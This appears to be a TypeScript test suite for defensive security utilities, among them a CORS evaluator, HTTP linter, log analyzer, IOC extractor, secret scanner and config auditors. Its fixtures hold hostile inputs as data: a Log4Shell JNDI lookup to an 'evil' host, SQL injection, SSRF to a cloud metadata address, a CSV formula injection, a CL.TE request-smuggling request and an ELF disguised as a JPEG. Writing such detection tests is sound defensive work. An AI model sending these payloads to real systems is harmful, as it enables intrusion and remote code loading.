import test from 'node:test';
import assert from 'node:assert/strict';

import { evaluateCorsPolicy } from '../src/utils/cors.ts';
import { lintRawHttp } from '../src/utils/httpLint.ts';
import { parseSshPublicKey } from '../src/utils/sshKey.ts';
import { extractIocs, defangFreeText, refangText, formatIocsCsv } from '../src/utils/ioc.ts';
import { auditSpfRecord, buildDmarcRecord, gradeDmarcRecord, buildMtaStsPolicy } from '../src/utils/emailAuth.ts';
import { analyzeSecurityLogs } from '../src/utils/logAnalyzer.ts';
import { analyzeBinaryPayload, calculateShannonEntropy } from '../src/utils/binaryInspector.ts';
import { calculateCvss31, parseCvssVector } from '../src/utils/cvss.ts';
import { auditOauthUrl, computeS256Challenge, generateCodeVerifier } from '../src/utils/oauth.ts';
import { auditSshdConfig } from '../src/utils/sshdAudit.ts';
import { scanSecrets } from '../src/utils/secretScanner.ts';

test('evaluateCorsPolicy catches wildcard+credentials and prefix-match bypasses', () => {
  const risky = evaluateCorsPolicy({
    allowOrigin: 'https://example.com',
    allowCredentials: true,
    allowMethods: ['GET', 'TRACE'],
    allowHeaders: ['*'],
    exposeHeaders: ['Set-Cookie'],
    maxAge: '99999',
    varyOrigin: false,
    reflectionMode: 'prefix-match',
    testOrigin: 'https://example.com.attacker.test',
  });
  assert.equal(risky.grade, 'F');
  assert.ok(risky.preflightNote.startsWith('MATCHED:'));
  assert.ok(risky.findings.some((f) => f.id === 'prefix-match'));
  assert.ok(risky.findings.some((f) => f.id === 'dangerous-method'));
  assert.ok(risky.findings.some((f) => f.id === 'exposed-sensitive'));

  const strict = evaluateCorsPolicy({
    allowOrigin: 'https://app.example.com',
    allowCredentials: true,
    allowMethods: ['GET', 'POST', 'OPTIONS'],
    allowHeaders: ['Content-Type', 'Authorization'],
    exposeHeaders: [],
    maxAge: '600',
    varyOrigin: true,
    reflectionMode: 'static',
    testOrigin: 'https://app.example.com.evil.test',
  });
  assert.equal(strict.grade, 'A');
  assert.ok(strict.preflightNote.startsWith('BLOCKED:'));
});

test('lintRawHttp flags CL.TE smuggling, duplicate Host, and insecure cookies', () => {
  const req = lintRawHttp(
    `POST /api/pay HTTP/1.1\nHost: a.example\nHost: b.example\nContent-Length: 10\nTransfer-Encoding: chunked\n\n{"ok":true}`
  );
  assert.ok(req.result);
  assert.ok(req.result.findings.some((f) => f.id === 'cl-te-conflict'));
  assert.ok(req.result.findings.some((f) => f.id === 'dup-host'));
  assert.ok(req.result.curlCommand?.includes('curl -i -X POST'));

  const res = lintRawHttp(`HTTP/1.1 200 OK\nServer: nginx/1.18.0\nSet-Cookie: sid=xyz; Path=/\n\nok`);
  assert.ok(res.result);
  assert.ok(res.result.findings.some((f) => f.id === 'cookie-0'));
  assert.ok(res.result.findings.some((f) => f.id === 'version-disclosure'));
});

test('parseSshPublicKey decodes Ed25519 key, computes SHA-256 fingerprint, and rejects PEM private keys', async () => {
  const sample =
    'restrict,from="203.0.113.0/24" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl ops@host';
  const parsed = await parseSshPublicKey(sample);
  assert.equal(parsed.algorithmFamily, 'Ed25519');
  assert.equal(parsed.rating, 'Strong');
  assert.equal(parsed.keySizeBits, 256);
  assert.ok(parsed.fingerprintSha256.startsWith('SHA256:'));
  assert.ok(parsed.fingerprintMd5.startsWith('MD5:'));
  assert.equal(parsed.options.length, 2);

  await assert.rejects(() => parseSshPublicKey('-----BEGIN OPENSSH PRIVATE KEY-----'));
});

test('IOC extractor defangs/refangs, deduplicates, and neutralizes CSV formula injection', () => {
  const report = extractIocs(
    'Hit hxxps://bad[.]example/a and 203[.]0[.]113[.]9 plus CVE-2024-3094 and T1059.001 twice T1059.001'
  );
  assert.ok(report.items.some((i) => i.type === 'ipv4' && i.value === '203.0.113.9'));
  assert.ok(report.items.some((i) => i.type === 'cve' && i.value === 'CVE-2024-3094'));
  assert.ok(report.items.some((i) => i.type === 'mitre' && i.value === 'T1059.001' && i.count === 2));
  assert.equal(refangText('hxxps://a[.]b/x'), 'https://a.b/x');
  assert.ok(defangFreeText('https://a.b/x').includes('hxxps://a[.]b/x'));

  const csv = formatIocsCsv([{ type: 'url', value: '=CMD|calc', defanged: '=CMD|calc', count: 1 }]);
  assert.ok(csv.includes('"\'=CMD|calc"'));
});

test('SPF lookup counter, DMARC builder/grader, and MTA-STS formatter work accurately', () => {
  const badSpf = auditSpfRecord(
    'v=spf1 include:a.com include:b.com include:c.com include:d.com include:e.com include:f.com include:g.com include:h.com include:i.com include:j.com include:k.com ptr +all'
  );
  assert.equal(badSpf.valid, false);
  assert.equal(badSpf.dnsLookups, 12);

  const dmarc = buildDmarcRecord({
    policy: 'reject',
    subdomainPolicy: 'reject',
    pct: 100,
    adkim: 's',
    aspf: 's',
    rua: 'dmarc@example.com',
    ruf: '',
    fo: '0',
    ri: '86400',
  });
  assert.equal(gradeDmarcRecord(dmarc).grade, 'A');
  assert.ok(buildMtaStsPolicy('enforce', ['mx.example.com'], 7).includes('max_age: 604800'));
});

test('analyzeSecurityLogs detects SQLi, Log4Shell, SSRF, and brute-force IPs', () => {
  const sample = [
    '203.0.113.5 - - [19/Dec/2026:01:00:01 +0000] "GET /.env HTTP/1.1" 404 100 "-" "sqlmap"',
    '203.0.113.5 - - [19/Dec/2026:01:00:02 +0000] "GET /x?id=1%27+UNION+SELECT+1 HTTP/1.1" 403 100 "-" "sqlmap"',
    '203.0.113.5 - - [19/Dec/2026:01:00:03 +0000] "GET /a?q=${jndi:ldap://evil} HTTP/1.1" 400 100 "-" "curl"',
    '203.0.113.5 - - [19/Dec/2026:01:00:04 +0000] "GET /p?u=http://169.254.169.254 HTTP/1.1" 403 100 "-" "curl"',
  ].join('\n');
  const res = analyzeSecurityLogs(sample);
  assert.equal(res.bruteForceIps.length, 1);
  assert.ok(res.alerts.some((a) => a.category.includes('Log4Shell')));
  assert.ok(res.alerts.some((a) => a.category.includes('SQL Injection')));
  assert.ok(res.alerts.some((a) => a.category.includes('SSRF')));
});

test('analyzeBinaryPayload detects ELF magic-byte mismatch, strings, and Shannon entropy', () => {
  const elf = new Uint8Array([
    0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00,
    ...Array.from(new TextEncoder().encode('/bin/sh')),
    0x00,
  ]);
  const res = analyzeBinaryPayload(elf, 'photo.jpg', 5);
  assert.equal(res.detectedSignatures[0]?.label, 'Linux ELF Binary');
  assert.equal(res.extensionMismatch, true);
  assert.ok(res.extractedStrings.includes('/bin/sh'));
  assert.equal(calculateShannonEntropy(new Uint8Array(64).fill(0x41)), 0);
});

test('CVSS v3.1 calculator matches FIRST specification vectors', () => {
  const maxVec = parseCvssVector('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H');
  assert.ok(maxVec.metrics);
  assert.equal(calculateCvss31(maxVec.metrics).score, 10.0);
  assert.equal(calculateCvss31(maxVec.metrics).severity, 'Critical');

  const log4j = parseCvssVector('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H');
  assert.ok(log4j.metrics);
  assert.equal(calculateCvss31(log4j.metrics).score, 9.8);

  const med = parseCvssVector('CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N');
  assert.ok(med.metrics);
  assert.equal(calculateCvss31(med.metrics).score, 5.4);
});

test('OAuth PKCE S256 generation and URL security auditor work accurately', async () => {
  const verifier = generateCodeVerifier(64);
  assert.equal(verifier.length, 64);
  const challenge = await computeS256Challenge(verifier);
  assert.equal(challenge.length, 43);

  const bad = auditOauthUrl(
    'https://auth.example.com/authorize?response_type=token&client_id=abc&redirect_uri=http://app.example.com/cb'
  );
  assert.ok(bad.findings.some((f) => f.title.includes('implicit')));
  assert.ok(bad.findings.some((f) => f.title.includes('HTTP redirect_uri')));
  assert.ok(bad.findings.some((f) => f.title.includes('state')));
});

test('auditSshdConfig scores weak configs low and hardened drop-in as A', () => {
  const weak = auditSshdConfig('PermitRootLogin yes\nPasswordAuthentication yes\nCiphers 3des-cbc');
  assert.equal(weak.grade, 'F');
  assert.ok(weak.weakAlgorithmsFound.includes('3des-cbc'));

  const hardened = auditSshdConfig(weak.hardenedConfig);
  assert.equal(hardened.grade, 'A');
  assert.equal(hardened.weakAlgorithmsFound.length, 0);
});

test('scanSecrets masks provider matches and detects high-entropy assignments', () => {
  const sample = [
    'DB=postgres://admin:super_secret_pw@db.local:5432/app',
    'API_TOKEN=9xK2mP7qR4tV8wZ1bN5cF3hJ6yL0dS',
    'SAFE=example_placeholder_value',
  ].join('\n');
  const findings = scanSecrets(sample, true);
  assert.ok(findings.some((f) => f.ruleId === 'db-uri'));
  assert.ok(findings.some((f) => f.ruleId === 'high-entropy-assignment'));
  assert.ok(!findings.some((f) => f.preview.includes('super_secret_pw')));
});
